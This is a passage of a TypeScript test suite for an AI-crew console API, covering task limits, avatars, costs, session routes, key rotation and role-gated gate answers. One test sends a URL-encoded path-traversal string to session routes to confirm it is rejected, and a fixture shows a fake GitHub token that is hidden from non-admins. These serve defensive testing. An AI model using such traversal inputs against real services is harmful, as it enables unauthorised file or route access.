    expect(((await response.json()) as { bot: { maxTasks: number } }).bot.maxTasks).toBe(3);
    expect(vi.mocked(bots.setMaxTasks)).toHaveBeenCalledWith('bot-1', 3);
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'bot.max_tasks_changed', target: 'openadlc-atlas-janedoe', payload: { maxTasks: 3, previous: 1 } }),
    );
  });

  it('starts what the seat turned away while it was full once it is raised, and not when it is lowered', async () => {
    await patch({ maxTasks: 2 });
    expect(seatFreed).toHaveBeenCalledWith('bot-1', 'openadlc-atlas-janedoe\'s tasks at once went up to 2');

    seatFreed.mockClear();
    vi.mocked(bots.getBotByName).mockImplementation(async (name: string) => (name === BUILDER.name ? ({ ...BUILDER, maxTasks: 3 } as never) : null));
    await patch({ maxTasks: 2 });
    await patch({ maxTasks: 3 });
    expect(seatFreed).not.toHaveBeenCalled();
  });

  it('refuses anything but a whole number from 1 to 16, storing nothing', async () => {
    for (const body of [{ maxTasks: 0 }, { maxTasks: 17 }, { maxTasks: 2.5 }, { maxTasks: '2' }, {}]) {
      const response = await patch(body);
      expect(response.status, JSON.stringify(body)).toBe(400);
    }
    expect(vi.mocked(bots.setMaxTasks)).not.toHaveBeenCalled();
    expect(vi.mocked(audit)).not.toHaveBeenCalled();
  });

  it('says which bot it does not know', async () => {
    expect((await patch({ maxTasks: 2 }, 'nobody')).status).toBe(404);
  });
});

describe('a crew member’s avatar, from /crew or Settings → Appearance', () => {
  const BUILDER = { id: 'bot-1', name: 'openadlc-atlas-janedoe', slot: 'builder', role: 'implement', engine: 'claude', avatar: null };
  const patch = (body: unknown) =>
    fetch(`${bridgeUrl}/v1/crew/openadlc-atlas-janedoe`, { method: 'PATCH', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });

  beforeEach(() => {
    vi.mocked(bots.getBotByName).mockImplementation(async (name: string) => (name === BUILDER.name ? (BUILDER as never) : null));
    vi.mocked(bots.setAppearance).mockReset().mockImplementation(async (_id: string, change: Record<string, unknown>) => ({ ...BUILDER, ...change }) as never);
    vi.mocked(audit).mockClear();
  });

  afterEach(() => {
    vi.mocked(bots.getBotByName).mockReset().mockResolvedValue(null);
  });

  it('stores a design or the initials, and audits it as its own change', async () => {
    for (const avatar of ['initials', 'dots', null]) {
      const response = await patch({ avatar });
      expect(response.status).toBe(200);
      expect(vi.mocked(bots.setAppearance)).toHaveBeenLastCalledWith('bot-1', { avatar });
    }
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'bot.avatar_changed', target: 'openadlc-atlas-janedoe', payload: { avatar: 'initials', previous: null } }),
    );
  });

  it('stores a color and an avatar sent together in one write, and audits each', async () => {
    const response = await patch({ color: 'sky', avatar: 'initials' });
    expect(response.status).toBe(200);
    expect(vi.mocked(bots.setAppearance)).toHaveBeenCalledTimes(1);
    expect(vi.mocked(bots.setAppearance)).toHaveBeenCalledWith('bot-1', { color: 'sky', avatar: 'initials' });
    expect(vi.mocked(audit).mock.calls.map(([entry]) => (entry as { action: string }).action)).toEqual(['bot.color_changed', 'bot.avatar_changed']);
  });

  it('refuses an avatar it does not draw, and stores neither field of a body that has one', async () => {
    for (const body of [{ avatar: 'claude' }, { avatar: 'https://example.com/a.gif' }, { avatar: 1 }, { avatar: 'initials', color: 'chartreuse' }, { color: 'rose', avatar: 'nope' }]) {
      const response = await patch(body);
      expect(response.status, JSON.stringify(body)).toBe(400);
    }
    const refused = await patch({ avatar: 'claude' });
    expect(((await refused.json()) as { error: string }).error).toContain('petals, dots, orbit, gear, initials');
    expect(vi.mocked(bots.setAppearance)).not.toHaveBeenCalled();
    expect(vi.mocked(audit)).not.toHaveBeenCalled();
  });
});

describe('a bot’s sessions, as the screen routes reach hostd', () => {
  const BUILDER = { id: 'bot-1', name: 'openadlc-atlas-janedoe', slot: 'builder', role: 'implement' };

  beforeEach(() => {
    vi.mocked(bots.getBotByName).mockImplementation(async (name: string) => (name === BUILDER.name ? (BUILDER as never) : null));
    vi.mocked(bots.getBotBySlot).mockImplementation(async (slot: string) => (slot === BUILDER.slot ? (BUILDER as never) : null));
  });

  afterEach(() => {
    vi.mocked(bots.getBotByName).mockReset().mockResolvedValue(null);
    vi.mocked(bots.getBotBySlot).mockReset().mockResolvedValue(null);
  });

  it('asks hostd nothing about a bot OpenADLC does not have, such as a path that climbs out', async () => {
    const escape = encodeURIComponent('../../engines/rollback#');
    for (const [method, path] of [
      ['POST', `/v1/sessions/${escape}/x/kill`],
      ['POST', `/v1/bots/${escape}/restart`],
      ['GET', `/v1/sessions/${escape}/x/pane`],
    ] as const) {
      const response = await fetch(`${bridgeUrl}${path}`, {
        method,
        ...(method === 'POST' ? { headers: { 'content-type': 'application/json' }, body: '{}' } : {}),
      });
      expect(response.status, path).toBe(404);
    }
    expect(asked).toEqual([]);
  });

  it('asks by the name the bot goes by, when the page still says its seat', async () => {
    const kill = await fetch(`${bridgeUrl}/v1/sessions/builder/main/kill`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: '{}',
    });
    expect(kill.status).toBe(200);
    expect(asked.map((one) => one.url)).toEqual(['/bots/openadlc-atlas-janedoe/sessions/main/kill']);
  });
});

describe('the month’s costs, as the console reads them', () => {
  let server: Server;
  let url: string;
  const ensureBudget = vi.fn(async (period: string) => ({ period, capUsd: 1500, spentUsd: 0, state: 'ok' }));

  beforeEach(async () => {
    const { HostdClient } = await import('./hostd-client.js');
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    ensureBudget.mockClear();
    Object.assign(costs, {
      currentPeriod: () => '2026-10',
      getBudget: vi.fn(async () => null),
      ensureBudget,
      spendByBot: vi.fn(async () => []),
      spendByRepo: vi.fn(async () => []),
      spendByDay: vi.fn(async () => []),
      listLedger: vi.fn(async () => []),
    });
    const router = new Router();
    registerConsoleApi(router, {
      config: { costs: { monthlyCapUsd: 1500, perTaskCapUsd: 15, warningAt: 0.8 } } as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
    });
    server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  it('makes this month’s budget when there is none', async () => {
    const response = await fetch(`${url}/v1/costs`);
    expect(response.status).toBe(200);
    expect(ensureBudget).toHaveBeenCalledWith('2026-10', 1500, 0.8);
  });

  it('writes no budget for another month a caller names, and refuses one that is not a month', async () => {
    const past = await fetch(`${url}/v1/costs?period=2026-01`);
    expect(past.status).toBe(200);
    expect(((await past.json()) as { budget: unknown }).budget).toBeNull();
    for (const period of ['junk', '2026-13', '2026-1', `${'x'.repeat(500)}`]) {
      expect((await fetch(`${url}/v1/costs?period=${period}`)).status, period).toBe(400);
    }
    expect(ensureBudget).not.toHaveBeenCalled();
  });

  it('lists a task as stopped at its cap only where it stops: a subscription task below its runaway guard is not', async () => {
    vi.mocked(tasks.listTasks).mockResolvedValueOnce([
      { id: 'key', subjectRef: 'api#1', costUsd: 15, costCapUsd: 15, billed: true },
      { id: 'sub-running', subjectRef: 'api#2', costUsd: 40, costCapUsd: 15, billed: false },
      { id: 'sub-guard', subjectRef: 'api#3', costUsd: 150, costCapUsd: 15, billed: false },
    ] as never);

    const body = (await (await fetch(`${url}/v1/costs`)).json()) as { stoppedAtCap: { id: string }[] };

    expect(body.stoppedAtCap.map((task) => task.id)).toEqual(['key', 'sub-guard']);
  });
});

describe('the Costs page’s range, from /v1/costs/usage', () => {
  let server: Server;
  let url: string;
  const usageByModel = vi.fn(async (_since: Date | null) => [
    { model: 'claude-opus-5', engine: 'claude', billed: true, costUsd: 3, tokensIn: 1_000_000, tokensOut: 10, cacheRead: 1_000_000, cacheWrite: 0, invocations: 2 },
    { model: 'claude-opus-5', engine: 'claude', billed: false, costUsd: 7, tokensIn: 100, tokensOut: 10, cacheRead: 0, cacheWrite: 0, invocations: 1 },
  ]);
  const usageSeries = vi.fn(async (_since: Date | null, _bucket: string) => []);
  const spendByBotSince = vi.fn(async (_since: Date | null) => []);
  const listLedger = vi.fn(async (_limit?: number, _since?: Date | null) => []);
  const refreshBudget = vi.fn();
  const ensureBudget = vi.fn();

  beforeEach(async () => {
    const { HostdClient } = await import('./hostd-client.js');
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    for (const mock of [usageByModel, usageSeries, spendByBotSince, listLedger, refreshBudget, ensureBudget]) mock.mockClear();
    Object.assign(costs, { usageByModel, usageSeries, spendByBotSince, listLedger, refreshBudget, ensureBudget });
    const router = new Router();
    registerConsoleApi(router, {
      config: { costs: { monthlyCapUsd: 1500, perTaskCapUsd: 15, warningAt: 0.9 } } as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
    });
    server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  it('answers each of the five ranges from its own start, hourly for 24h and daily otherwise', async () => {
    const spans: Record<string, number | null> = { '24h': 1, '7d': 7, '30d': 30, '90d': 90, all: null };
    for (const [range, days] of Object.entries(spans)) {
      usageByModel.mockClear();
      usageSeries.mockClear();
      const response = await fetch(`${url}/v1/costs/usage?range=${range}`);
      expect(response.status, range).toBe(200);
      const body = (await response.json()) as { range: string; bucket: string; since: string | null; until: string };
      expect(body.range).toBe(range);
      expect(body.bucket).toBe(range === '24h' ? 'hour' : 'day');
      const since = usageByModel.mock.calls[0]?.[0] ?? null;
      if (days === null) {
        expect(since, range).toBeNull();
        expect(body.since).toBeNull();
      } else {
        expect(Date.parse(body.until) - (since as Date).getTime(), range).toBe(days * 24 * 60 * 60 * 1000);
        expect(body.since).toBe((since as Date).toISOString());
      }
      expect(usageSeries.mock.calls[0]?.[1]).toBe(body.bucket);
    }
    expect(listLedger.mock.calls.every((call) => call[0] === 50)).toBe(true);
  });

  it('reads 30 days when no range is named, and refuses any other, naming the five', async () => {
    const plain = (await (await fetch(`${url}/v1/costs/usage`)).json()) as { range: string };
    expect(plain.range).toBe('30d');
    for (const range of ['1y', '30', 'ALL']) {
      const response = await fetch(`${url}/v1/costs/usage?range=${range}`);
      expect(response.status, range).toBe(400);
      expect(await response.text()).toContain('24h, 7d, 30d, 90d, all');
    }
  });

  it('keeps billed and estimated apart, prices the cache’s savings, and writes no budget', async () => {
    const body = (await (await fetch(`${url}/v1/costs/usage?range=7d`)).json()) as {
      totals: { billedUsd: number; estimateUsd: number; cacheSavings: { billedUsd: number; estimateUsd: number } };
    };
    expect(body.totals.billedUsd).toBe(3);
    expect(body.totals.estimateUsd).toBe(7);
    expect(body.totals.cacheSavings.billedUsd).toBeCloseTo(4.5, 6);
    expect(body.totals.cacheSavings.estimateUsd).toBe(0);
    expect(refreshBudget).not.toHaveBeenCalled();
    expect(ensureBudget).not.toHaveBeenCalled();
  });
});

describe('a bot’s sessions on the crew page', () => {
  const BUILDER = { id: 'bot-1', name: 'openadlc-atlas-janedoe', slot: 'builder', role: 'implement' };
  const SESSION = { id: 's-1', name: 'implement-1', cmd: 'claude', state: 'working', pid: 7, lastLine: 'export GH_TOKEN=ghp_secret', observedAt: '2026-10-04T10:00:00Z' };

  async function asRole(role: 'admin' | 'user') {
    const { HostdClient } = await import('./hostd-client.js');
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const router = new Router(undefined, undefined, undefined, async () => role);
    registerConsoleApi(router, {
      config: {} as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
    });
    const server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    try {
      const response = await fetch(`http://127.0.0.1:${(server.address() as AddressInfo).port}/v1/bots/${BUILDER.name}`);
      return (await response.json()) as { sessions: Record<string, unknown>[] };
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  }

  beforeEach(() => {
    vi.mocked(bots.getBotByName).mockImplementation(async (name: string) => (name === BUILDER.name ? (BUILDER as never) : null));
    Object.assign(sessions, { listSessions: vi.fn(async () => [SESSION]) });
    Object.assign(credentials, { getCredential: vi.fn(async () => null) });
  });

  afterEach(() => {
    vi.mocked(bots.getBotByName).mockReset().mockResolvedValue(null);
  });

  it('leaves out the last line a session printed for a user, which is its screen', async () => {
    const seen = await asRole('user');
    expect(seen.sessions).toEqual([{ id: 's-1', name: 'implement-1', cmd: 'claude', state: 'working', pid: 7, observedAt: '2026-10-04T10:00:00Z' }]);
  });

  it('shows it to an admin, who may watch the screen itself', async () => {
    expect((await asRole('admin')).sessions[0]?.lastLine).toBe('export GH_TOKEN=ghp_secret');
  });
});

describe('whether a bot’s last task landed, as the crew list says it for its thread', () => {
  // #18 merged as #19; #16 is still being built.
  const ISSUE = { repoId: 'repo-1', repoName: 'openadlc-testbed', title: 'Let the board filter by label', labels: [], url: null, updatedAt: '2026-10-04T09:00:00Z' };
  const MERGED = { ...ISSUE, id: 'issue-18', number: 18, stage: 'merged', prNumber: 19 };
  const BUILDING = { ...ISSUE, id: 'issue-16', number: 16, stage: 'build', prNumber: null };
  const CREW = [
    { id: 'bot-builder', name: 'openadlc-atlas-janedoe', slot: 'builder', role: 'implement' },
    { id: 'bot-second-builder', name: 'openadlc-bolt-janedoe', slot: 'second-builder', role: 'implement' },
    { id: 'bot-sre', name: 'openadlc-sre-janedoe', slot: 'sre', role: 'sre' },
  ];
  const failed = (botId: string, kind: string, subjectRef: string) => ({
    id: `task-${botId}`,
    botId,
    repoId: 'repo-1',
    kind,
    subjectRef,
    state: 'failed',
    exitReason: 'engine exited 1',
    branch: null,
    round: 0,
    costUsd: 0.42,
    createdAt: '2026-10-04T09:00:00Z',
    startedAt: '2026-10-04T09:01:00Z',
    endedAt: '2026-10-04T09:30:00Z',
  });
  const LAST = [
    failed('bot-builder', 'implement', 'openadlc-testbed#18'),
    failed('bot-second-builder', 'implement', 'openadlc-testbed#16'),
    // Filed under the merged pull request, where a deploy's work starts.
    failed('bot-sre', 'deploy', 'openadlc-testbed#19'),
  ];

  beforeEach(() => {
    vi.mocked(bots.listBots).mockResolvedValueOnce(CREW as never);
    vi.mocked(issues.listIssues).mockResolvedValue([MERGED, BUILDING] as never);
    vi.mocked(tasks.listTasks).mockImplementation((async (filter: { botId?: string; states?: string[] }) =>
      LAST.filter((task) => task.botId === filter.botId && (filter.states ?? []).includes(task.state))) as never);
    Object.assign(sessions, { listSessions: vi.fn(async () => []) });
    Object.assign(credentials, { getCredential: vi.fn(async () => ({ status: 'active', tokenExpiresAt: null })) });
  });

  afterEach(() => {
    vi.mocked(issues.listIssues).mockReset();
  });

  async function lastTasks(): Promise<Record<string, { landed?: boolean } | null>> {
    const body = (await (await fetch(`${bridgeUrl}/v1/bots`)).json()) as { bots: { name: string; lastTask: { landed?: boolean } | null }[] };
    return Object.fromEntries(body.bots.map((bot) => [bot.name, bot.lastTask]));
  }

  it('says a build that failed on an issue that merged since has landed', async () => {
    expect((await lastTasks())['openadlc-atlas-janedoe']).toMatchObject({ kind: 'implement', state: 'failed', landed: true });
  });

  it('says a build that failed on an issue still in Build has not', async () => {
    expect((await lastTasks())['openadlc-bolt-janedoe']).toMatchObject({ kind: 'implement', state: 'failed', landed: false });
  });

  it('says a deploy that failed on a merged issue has not, since the merge is where its work starts', async () => {
    expect((await lastTasks())['openadlc-sre-janedoe']).toMatchObject({ kind: 'deploy', state: 'failed', issue: { number: 18 }, landed: false });
  });
});

describe('who stopped a bot’s last task, as the crew list says it for its thread', () => {
  const CREW = [
    { id: 'bot-lead', name: 'openadlc-lead-janedoe', slot: 'lead-reviewer', role: 'review_lead' },
    { id: 'bot-second', name: 'openadlc-second-janedoe', slot: 'second-reviewer', role: 'review_second' },
    { id: 'bot-builder', name: 'openadlc-atlas-janedoe', slot: 'builder', role: 'implement' },
  ];
  const stopped = (botId: string, exitReason: string) => ({
    id: `task-${botId}`,
    botId,
    repoId: 'repo-1',
    kind: 'review',
    subjectRef: 'openadlc-testbed#19',
    state: 'stopped',
    exitReason,
    branch: null,
    round: 1,
    costUsd: 0.2,
    createdAt: '2026-10-22T09:00:00Z',
    startedAt: '2026-10-22T09:01:00Z',
    endedAt: '2026-10-22T09:30:00Z',
  });
  const LAST = [
    stopped('bot-lead', 'stopped by the bridge: its pull request merged'),
    // As a bridge before it recorded its own stops.
    stopped('bot-second', 'stopped by a person from the console (bridge): its pull request closed'),
    stopped('bot-builder', 'stopped by a person from the console (janedoe@example.com): taking it over'),
  ];

  beforeEach(() => {
    vi.mocked(bots.listBots).mockResolvedValueOnce(CREW as never);
    vi.mocked(issues.listIssues).mockResolvedValue([] as never);
    vi.mocked(tasks.listTasks).mockImplementation((async (filter: { botId?: string; states?: string[] }) =>
      LAST.filter((task) => task.botId === filter.botId && (filter.states ?? []).includes(task.state))) as never);
    // A review's summary counts the fixes its round answers.
    Object.assign(tasks, { listTasksForSubjects: vi.fn(async () => []) });
    Object.assign(sessions, { listSessions: vi.fn(async () => []) });
    Object.assign(credentials, { getCredential: vi.fn(async () => ({ status: 'active', tokenExpiresAt: null })) });
  });

  afterEach(() => {
    vi.mocked(issues.listIssues).mockReset();
    delete (tasks as { listTasksForSubjects?: unknown }).listTasksForSubjects;
  });

  async function lastTasks(): Promise<Record<string, { stoppedByAPerson?: boolean; stoppedByTheBridge?: boolean } | null>> {
    const body = (await (await fetch(`${bridgeUrl}/v1/bots`)).json()) as { bots: { name: string; lastTask: { stoppedByAPerson?: boolean } | null }[] };
    return Object.fromEntries(body.bots.map((bot) => [bot.name, bot.lastTask]));
  }

  it('does not count a stop the bridge made, when a pull request merged or closed, as a person’s', async () => {
    const last = await lastTasks();
    expect(last['openadlc-lead-janedoe']).toMatchObject({ state: 'stopped', stoppedByAPerson: false, stoppedByTheBridge: true });
    expect(last['openadlc-second-janedoe']).toMatchObject({ state: 'stopped', stoppedByAPerson: false, stoppedByTheBridge: true });
  });

  it('still counts a person’s Stop as theirs', async () => {
    expect((await lastTasks())['openadlc-atlas-janedoe']).toMatchObject({ state: 'stopped', stoppedByAPerson: true, stoppedByTheBridge: false });
  });
});

describe('what intake does next, on the crew page', () => {
  it('is the oldest request still tried, not one the queue gave up on', async () => {
    // A request the queue stopped trying waits for a person's Try again, in
    // Needs you; named as intake's next, it sat there as if it would start.
    const { queueOf } = await import('./api.js');
    stored.requests = [
      { id: 'aaaaaaaa-1111', state: 'queued', createdAt: '2026-10-04T09:00:00Z', text: 'Add a header', queueAttempts: 5, queueReason: 'intake is not ready' },
      { id: 'bbbbbbbb-2222', state: 'queued', createdAt: '2026-10-04T09:05:00Z', text: 'Add a footer\nWith the year', queueAttempts: 1, queueReason: 'no such repository' },
    ];

    const queue = await queueOf({ role: 'intake' }, [], new Set(), () => null);

    expect(queue.next).toEqual({ ref: 'request:bbbbbbbb', title: 'Add a footer' });
    stored.requests = [];
  });
});

describe('a seat running past its tasks at once, on the crew page', () => {
  const task = (id: string, subjectRef: string, state: string, createdAt: string) => ({ id, subjectRef, state, createdAt });
  const titles: Record<string, string> = { 'openadlc#137': 'Design the task database', 'openadlc#141': 'Design the board filter' };
  const titleOf = (ref: string) => titles[ref] ?? null;

  afterEach(() => {
    delete (tasks as { resumedAfterAnswer?: unknown }).resumedAfterAnswer;
  });

  it('names the task a person’s answer resumed beside the work that took the seat while it waited', async () => {
    // system-engineer, one at once: #137's design paused on a question, #141
    // started beside it, and the answer resumed #137 with the seat full.
    const { queueOf } = await import('./api.js');
    const resumedAfterAnswer = vi.fn(async () => new Set(['task-137']));
    Object.assign(tasks, { resumedAfterAnswer });

    const queue = await queueOf(
      { role: 'spec', maxTasks: 1 },
      [task('task-141', 'openadlc#141', 'running', '2026-10-23T13:46:00Z'), task('task-137', 'openadlc#137', 'running', '2026-10-23T05:50:00Z')],
      new Set(),
      titleOf,
    );

    expect(queue).toMatchObject({ running: 2, waiting: 0, queued: 0, resumed: [{ ref: 'openadlc#137', title: 'Design the task database' }] });
    expect(resumedAfterAnswer).toHaveBeenCalledWith(['task-141', 'task-137']);
  });

  it('asks nothing of a seat within its tasks at once, where a paused task waiting on a person is not running', async () => {
    const { queueOf } = await import('./api.js');
    const resumedAfterAnswer = vi.fn(async () => new Set(['task-137']));
    Object.assign(tasks, { resumedAfterAnswer });

    const queue = await queueOf(
      { role: 'spec', maxTasks: 1 },
      [task('task-141', 'openadlc#141', 'running', '2026-10-23T13:46:00Z'), task('task-137', 'openadlc#137', 'paused', '2026-10-23T05:50:00Z')],
      new Set(['task-137']),
      titleOf,
    );

    expect(queue).toMatchObject({ running: 1, waiting: 1, resumed: [] });
    expect(resumedAfterAnswer).not.toHaveBeenCalled();
  });

  it('names none when what resumed them cannot be read', async () => {
    const { queueOf } = await import('./api.js');
    Object.assign(tasks, { resumedAfterAnswer: vi.fn(async () => Promise.reject(new Error('Connection terminated'))) });

    const queue = await queueOf(
      { role: 'implement', maxTasks: 1 },
      [task('task-1', 'openadlc#1', 'running', '2026-10-23T10:00:00Z'), task('task-2', 'openadlc#2', 'running', '2026-10-23T11:00:00Z')],
      new Set(),
      titleOf,
    );

    expect(queue).toMatchObject({ running: 2, resumed: [] });
  });
});

describe('rotating the key the crew’s posts are signed with', () => {
  const rotate = vi.fn(async (options: { dropOld?: boolean }) => ({
    kid: 'newkid01',
    retiredKid: 'oldkid01',
    checksUntil: options.dropOld ? null : '2026-11-03T00:00:00.000Z',
  }));

  async function serve(attribution: unknown): Promise<{ url: string; close: () => Promise<void> }> {
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const { HostdClient } = await import('./hostd-client.js');
    const { authorize } = await import('./roles.js');
    const people: Record<string, 'admin' | 'user'> = { 'admin@exampleco.test': 'admin', 'user@exampleco.test': 'user' };
    const lookup = { roleOf: async (identity: string) => people[identity] ?? null, admins: async () => ['admin@exampleco.test'], refused: async () => undefined };
    const router = new Router(undefined, undefined, undefined, (method, path, identity) => authorize(lookup, method, path, identity));
    registerConsoleApi(router, {
      config: {} as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {} as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
      attribution: attribution as never,
    });
    const server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    return {
      url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`,
      close: () => new Promise<void>((resolve) => server.close(() => resolve())),
    };
  }

  const call = (url: string, identity: string, body?: unknown) =>
    fetch(`${url}/v1/attribution/rotate`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-openadlc-identity': identity },
      body: body === undefined ? undefined : JSON.stringify(body),
    });

  beforeEach(() => {
    rotate.mockClear();
    vi.mocked(audit).mockClear();
  });

  it('is refused to a user', async () => {
    const bridge = await serve({ rotate });
    try {
      expect((await call(bridge.url, 'user@exampleco.test')).status).toBe(403);
      expect(rotate).not.toHaveBeenCalled();
      expect(vi.mocked(audit)).not.toHaveBeenCalled();
    } finally {
      await bridge.close();
    }
  });

  it('rotates for an admin and records who did it, by key id only', async () => {
    const bridge = await serve({ rotate });
    try {
      const routine = await call(bridge.url, 'admin@exampleco.test');
      expect(routine.status).toBe(200);
      expect(await routine.json()).toEqual({ kid: 'newkid01', retiredKid: 'oldkid01', oldKeyChecksUntil: '2026-11-03T00:00:00.000Z' });
      expect(rotate).toHaveBeenLastCalledWith({ dropOld: false });
      expect(vi.mocked(audit)).toHaveBeenLastCalledWith({
        actor: 'admin@exampleco.test',
        action: 'attribution.rotated',
        target: 'install',
        payload: { kid: 'newkid01', retiredKid: 'oldkid01', droppedOld: false },
      });

      const leak = await call(bridge.url, 'admin@exampleco.test', { dropOld: true });
      expect(await leak.json()).toEqual({ kid: 'newkid01', retiredKid: 'oldkid01', oldKeyChecksUntil: null });
      expect(rotate).toHaveBeenLastCalledWith({ dropOld: true });
      expect(vi.mocked(audit)).toHaveBeenLastCalledWith(expect.objectContaining({ payload: { kid: 'newkid01', retiredKid: 'oldkid01', droppedOld: true } }));

      expect((await call(bridge.url, 'admin@exampleco.test', { dropOld: 'yes' })).status).toBe(400);
    } finally {
      await bridge.close();
    }
  });

  it('says so where the bridge signs nothing', async () => {
    const bridge = await serve(undefined);
    try {
      const response = await call(bridge.url, 'admin@exampleco.test');
      expect(response.status).toBe(503);
      expect(await response.json()).toEqual({ error: 'this bridge signs nothing' });
    } finally {
      await bridge.close();
    }
  });
});

/**
 * Only an admin's "continue" at a cost cap goes past a spent monthly cap
 * (`Gates.answer`), so each console route that answers a gate passes on the
 * role the router gave the person. The item route's is in item-routes.test.ts.
 */
describe('the console role reaching a gate answer', () => {
  async function answerAs(role: 'admin' | 'user', path: string, body: Record<string, unknown>) {
    const { HostdClient } = await import('./hostd-client.js');
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    const answers: Record<string, unknown>[] = [];
    const router = new Router(undefined, undefined, undefined, async () => role);
    registerConsoleApi(router, {
      config: {} as never,
      hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
      actors: {} as never,
      invitations: {} as never,
      automation: {} as never,
      gates: {
        answer: async (input: Record<string, unknown>) => {
          answers.push(input);
          // As `Gates.answer` does where it claims the gate, whatever the route.
          await audit({ actor: String(input.answeredBy), action: 'gate.answer', target: String(input.gateId), payload: { channel: input.via } });
          return { answer: String(input.reply), taskId: null, held: true };
        },
      } as never,
      taskService: {} as never,
      threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
      onboarding: {} as never,
      webhookSetup: {} as never,
      repoSetup: {} as never,
    });
    const server = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    try {
      const response = await fetch(`http://127.0.0.1:${(server.address() as AddressInfo).port}${path}`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify(body),
      });
      expect(response.status).toBe(200);
      return answers;
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  }

  // The route wrote its own row as well as the one `Gates` writes, so every
  // answer from the console's gate route was audited twice.
  it('is audited once from the gate answer route, by Gates, as the console gate', async () => {
    vi.mocked(audit).mockClear();

    expect(await answerAs('user', '/v1/gates/gate-1/answer', { answer: '1' })).toEqual([expect.objectContaining({ via: 'console-gate' })]);

    const rows = vi.mocked(audit).mock.calls.filter(([entry]) => entry.action === 'gate.answer');
    expect(rows).toHaveLength(1);
  });

  it('passes it from the gate answer route', async () => {
    expect(await answerAs('user', '/v1/gates/gate-1/answer', { answer: '1' })).toEqual([expect.objectContaining({ gateId: 'gate-1', role: 'user' })]);
    expect(await answerAs('admin', '/v1/gates/gate-1/answer', { answer: '1' })).toEqual([expect.objectContaining({ role: 'admin' })]);
  });

  it("passes it from a bot panel's message that answers the open question", async () => {
    vi.mocked(bots.getBotByName).mockResolvedValue({ id: 'bot-intake', name: 'ottoexampleco' } as never);
    vi.mocked(threads.listOpenGates).mockResolvedValue([{ id: 'gate-1', taskId: 'task-1' }] as never);
    vi.mocked(tasks.getTask).mockResolvedValue({ id: 'task-1', botId: 'bot-intake', subjectRef: 'openadlc-testbed#5' } as never);
    try {
      expect(await answerAs('user', '/v1/threads/ottoexampleco/messages', { text: '1', subject: 'openadlc-testbed#5' })).toEqual([
        expect.objectContaining({ gateId: 'gate-1', role: 'user', via: 'thread' }),
      ]);
    } finally {
      vi.mocked(bots.getBotByName).mockResolvedValue(null);
      vi.mocked(threads.listOpenGates).mockResolvedValue([]);
      vi.mocked(tasks.getTask).mockResolvedValue(null);
    }
  });
});

describe('a refusal says what to do', () => {
  it('refuses a request with no intake seat as the crew’s to change, and says how', async () => {
    vi.mocked(bots.listBots).mockResolvedValueOnce([] as never);
    const response = await fetch(`${bridgeUrl}/v1/requests`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ text: 'Add a dark mode' }),
    });
    expect(response.status).toBe(409);
    expect(((await response.json()) as { error: string }).error).toBe(
      'no intake bot is configured; add an intake seat to config/bots.yaml and run openadlc up',
    );
  });

  it('asks for the bot by its query parameter', async () => {
    const response = await fetch(`${bridgeUrl}/v1/github/suggest-login`);
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toBe('say which bot: ?bot=<seat>');
  });
});

/**
 * A console action answers once its decision is in the database, and what is
 * left — GitHub's comment and label, hostd's resume or start — runs after.
 * An answer to #27's builder took 30 seconds on a live install, and the
 * person pressed Approve again and again while nothing changed.
 */
describe('a console action, answered before GitHub and hostd', () => {
  describe('an answer to a question', () => {
    const TASK = {
      id: 'task-27',
